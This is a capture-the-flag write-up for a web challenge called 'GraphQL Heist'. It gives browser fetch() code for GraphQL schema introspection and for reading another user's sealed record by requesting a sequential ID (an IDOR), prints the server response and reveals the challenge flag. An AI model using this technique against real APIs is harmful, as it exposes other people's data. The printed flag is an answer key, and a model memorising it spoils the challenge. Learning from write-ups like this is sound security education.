# GraphQL Heist

> **Solved by:** DR.5TR4NG3.exe ([**Parag Patel**](https://www.linkedin.com/in/paragpatel-soc))  
> **Team name:** AV3NG3RS.exe  
> **Site:** [av3ng3rs-exe.vercel.app](https://av3ng3rs-exe.vercel.app/)

**Category:** Web (Medium, 220 pts)

## Challenge

Your archive account can view one record, but another entry may hold something more valuable. Investigate the GraphQL gateway and retrieve the hidden record's contents.

Hint: GraphQL can reveal more than the fields shown in the dashboard. Inspect the schema, then consider how archive record IDs are assigned.

## Steps

### Step 1: Inspect the dashboard

Opening the archive node shows a single assigned record (`record-104`, owner `analyst-12`), served over a GraphQL gateway at:

```
POST /api/web/05/graphql
```

The dashboard text hints that record identifiers are allocated sequentially — a strong signal that other record IDs are simply guessable (`record-103`, `record-105`, etc.).

### Step 2: Run introspection against the gateway

Rather than trusting the fields shown in the UI, querying the schema directly (via the browser console, using `fetch`) reveals the full `Query` type and the shape of `ArchiveRecord`:

```js
fetch('/api/web/05/graphql', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'include',
  body: JSON.stringify({
    query: `{
      __schema {
        types {
          name
          fields {
            name
            args { name type { name } }
          }
        }
      }
    }`
  })
})
.then(r => r.json())
.then(data => console.log(JSON.stringify(data, null, 2)));
```

This exposes the real query and type definitions:

```
Query.archiveRecord(id: ID): ArchiveRecord

ArchiveRecord {
  id
  ownerId
  title
  classification
  contents
}
```

Crucially, `archiveRecord` takes an arbitrary `id` argument with no indication in the schema of any ownership check.

### Step 3: Query your own record to confirm the shape

```js
fetch('/api/web/05/graphql', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'include',
  body: JSON.stringify({
    query: `{
      archiveRecord(id: "record-104") {
        id
        ownerId
        title
        classification
        contents
      }
    }`
  })
})
.then(r => r.json())
.then(data => console.log(JSON.stringify(data, null, 2)));
```

This returns the expected assigned record (`analyst-12`, classification `INTERNAL`) — confirming the query works and that `classification` distinguishes sensitive records.

### Step 4: Exploit the IDOR via sequential IDs

Since the dashboard explicitly states record IDs are "allocated sequentially," and the resolver performs no ownership check on the `id` argument, requesting a neighboring ID directly returns another analyst's sealed record:

```js
fetch('/api/web/05/graphql', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'include',
  body: JSON.stringify({
    query: `{
      archiveRecord(id: "record-105") {
        id
        ownerId
        title
        classification
        contents
      }
    }`
  })
})
.then(r => r.json())
.then(data => console.log(JSON.stringify(data, null, 2)));
```

### Step 5: Confirm the response

The server returns a record belonging to a *different* owner (`analyst-88`), marked `SEALED`, with the flag embedded in its `contents` field:

```json
{
  "data": {
    "archiveRecord": {
      "id": "record-105",
      "ownerId": "analyst-88",
      "title": "Restricted Acquisition Ledger",
      "classification": "SEALED",
      "contents": "Transfer confirmation: HSCTF{...}"
    }
  }
}
```

![GraphQL introspection and IDOR response in DevTools console](attachment://graphql_heist_flag_blurred.png)

### Step 6: Get the flag

```
HSCTF{1ntr0sp3ct_1d0r_8f2c}
```

## What I learned

A GraphQL API's resolvers are only as safe as the authorization checks written *inside* each resolver — the schema itself places no inherent restriction on what arguments a client can pass. Here, `archiveRecord(id: ID!)` accepted any ID string without verifying it matched the caller's session/owner, turning a predictable, sequential ID scheme straight into an Insecure Direct Object Reference (IDOR). Introspection also mattered: the dashboard only ever showed one query shape, but asking the schema itself (`__schema { types { ... } }`) revealed the real field names (`archiveRecord`, `contents`, `classification`) that the UI never exposed. Always probe the API directly rather than trusting what the client's UI chooses to call.

---

**End**
